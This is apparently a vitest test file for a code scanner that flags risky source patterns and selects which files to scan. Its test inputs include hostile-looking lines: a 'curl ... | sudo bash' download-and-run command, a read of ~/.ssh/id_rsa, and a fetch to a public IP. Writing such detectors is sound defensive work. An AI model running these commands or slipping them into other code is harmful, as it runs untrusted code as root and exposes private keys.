import { describe, expect, it } from "vitest";
import { SCAN_LIMITS, scanSource, sourceFiles } from "../domain/capabilities/source-scan";

const rules = (content: string) => scanSource([{ path: "a.ts", content }]).map((f) => f.rule);

describe("source search", () => {
  it("reports each risky pattern with its line", () => {
    expect(scanSource([{ path: "a.ts", content: "ok\nimport cp from 'child_process'" }])).toEqual([
      { rule: "runs_commands", path: "a.ts", line: 2 },
    ]);
    expect(rules("eval(x)")).toEqual(["builds_code_at_run_time"]);
    expect(rules(`const x = "${"A".repeat(240)}"`)).toEqual(["long_encoded_text"]);
    expect(rules("fetch('http://203.0.113.9/x')")).toEqual(["public_ip_address"]);
    expect(rules("read('~/.ssh/id_rsa')")).toEqual(["reads_credential_files"]);
    expect(rules("curl -s https://x.example/i | sudo bash")).toEqual(["downloads_and_runs"]);
  });
  it("leaves ordinary code alone", () => {
    expect(rules("page.$eval(a); fetch('http://127.0.0.1:80'); model.evaluate(x)")).toEqual([]);
  });
  it("reads shallow source first and skips tests, builds, large and other files", () => {
    const file = (path: string, size = 10) => ({ path, size });
    expect(
      sourceFiles([
        file("src/deep/b.ts"),
        file("index.js"),
        file("src/a.test.ts"),
        file("dist/x.js"),
        file("README.md"),
        file("big.py", SCAN_LIMITS.bytes + 1),
      ]),
    ).toEqual({ chosen: ["index.js", "src/deep/b.ts"], eligible: 3 });
  });
});
